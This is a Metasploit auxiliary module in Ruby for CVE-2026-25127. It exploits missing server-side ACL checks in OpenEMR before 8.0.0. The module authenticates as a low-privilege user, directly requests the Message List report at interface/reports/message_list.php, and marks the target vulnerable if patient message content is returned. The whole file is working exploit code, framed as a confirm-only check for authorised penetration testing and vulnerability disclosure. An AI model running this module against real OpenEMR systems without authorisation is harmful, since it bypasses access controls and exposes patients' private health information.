##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message List Report Broken Access Control',
        'Description' => %q{
          interface/reports/message_list.php in OpenEMR prior to 8.0.0 lacked a
          server-side ACL check, so a low-privilege user without the patients/med
          ACL could view the patient Message List report simply by requesting it
          directly. Patch ad902d6 (released in 8.0.0) adds the missing
          AclMain::aclCheckCore('patients','med') gate.

          This is a confirm-only module: it authenticates as a low-privilege
          Front Office user and verifies that the Message List report is returned
          instead of an authorization denial, proving the broken access control.
        },
        'Author' => [
          'Rezwanul Haque', # original research author (patch-commit synthesis)
          'AMENDER' # module author
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25127']
        ],
        'DisclosureDate' => '2026-02-20',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/openemr/']),
        OptString.new('USERNAME', [true, 'Username of a low-privilege OpenEMR account', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password for the OpenEMR account', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default'])
      ]
    )
  end

  def site
    datastore['SITE']
  end

  # Authenticate directly against main_screen.php (matches the working PoC:
  # fresh session, no pre-seed). OpenEMR 302/303-redirects to a URL containing
  # token_main on success. Returns the authenticated cookie string, or nil.
  def authenticate
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'].to_s,
        'languageChoice' => '1'
      }
    )
    return nil unless res

    # Transport-OK codes only; detect auth success by the token_main redirect.
    unless [200, 301, 302, 303].include?(res.code)
      vprint_error("Login returned unexpected HTTP #{res.code}")
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    unless location =~ /token_main/
      if location =~ /login_screen\.php/ || location =~ /error=1/ ||
         body =~ /login_screen\.php/ || body =~ /error=1/
        vprint_error('Login rejected (returned to login screen)')
      else
        vprint_error('Login did not return a token_main redirect; session not authenticated')
      end
      return nil
    end

    # The login POST establishes the authenticated PHP session cookie.
    cookies = res.get_cookies
    return nil if cookies.to_s.empty?

    cookies
  end

  def run
    print_status("Authenticating as low-privilege user '#{datastore['USERNAME']}' on #{peer} ...")
    cookies = authenticate
    if cookies.nil?
      print_error('Authentication failed; cannot continue')
      return
    end
    print_good('Authenticated as low-privilege user; session established')

    print_status('Requesting the Message List report (authz bypass probe) ...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      'cookie' => cookies,
      'vars_get' => { 'site' => site }
    )

    unless res
      print_error('No response from the Message List report endpoint')
      return
    end

    body = res.body.to_s

    fail_markers = [
      'Not authorized', 'Access denied', 'login_screen.php', 'unauthorized',
      'Site ID is missing', 'session timeout'
    ]
    hit = fail_markers.find { |m| body =~ /#{Regexp.escape(m)}/i }
    if hit
      print_error("Access correctly denied or session invalid (matched: #{hit}) -- target not vulnerable or login lost")
      return
    end

    unless res.code == 200 && body =~ /Message List/i
      print_error("Report content not found (HTTP #{res.code}); could not confirm the vulnerability")
      return
    end

    print_good('Vulnerable: low-privilege user retrieved the Message List report without the patients/med ACL')
    print_good("Evidence: response body contains the 'Message List' report content (HTTP #{res.code})")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Message List Report Broken Access Control (CVE-2026-25127)',
      info: 'Low-privilege user retrieved interface/reports/message_list.php without the patients/med ACL',
      refs: references
    )
  end
end
